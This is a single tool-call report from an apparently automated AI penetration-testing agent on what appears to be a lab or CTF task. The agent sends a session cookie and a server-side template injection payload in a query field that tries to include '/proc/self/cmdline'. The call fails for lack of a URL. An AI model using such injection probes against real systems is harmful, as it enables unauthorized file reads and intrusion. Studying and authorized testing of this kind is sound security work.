# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-12
- **Call ID**: 3JDREgMGlUKRg1aP6AQXmHG9DxD

## Parameters

Parameter generation took **6.71s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "params": {
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "https": "auto",
    "method": "GET",
    "query-params": "principal={%include '/proc/self/cmdline'%}&payment=212.47&term=60",
    "redirect-times": 0,
    "show-request": "no",
    "timeout": 10
  },
  "call_expectations": "~5s; expect 500 TemplateNotFound confirming include restricted to templates dir; if 200 with null-separated cmdline content then absolute path escape works"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%include '/proc/self/cmdline'%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[error] either 'url' (URL mode) or 'packet' (Packet mode) must be provided
``````````

## STDERR

(empty)
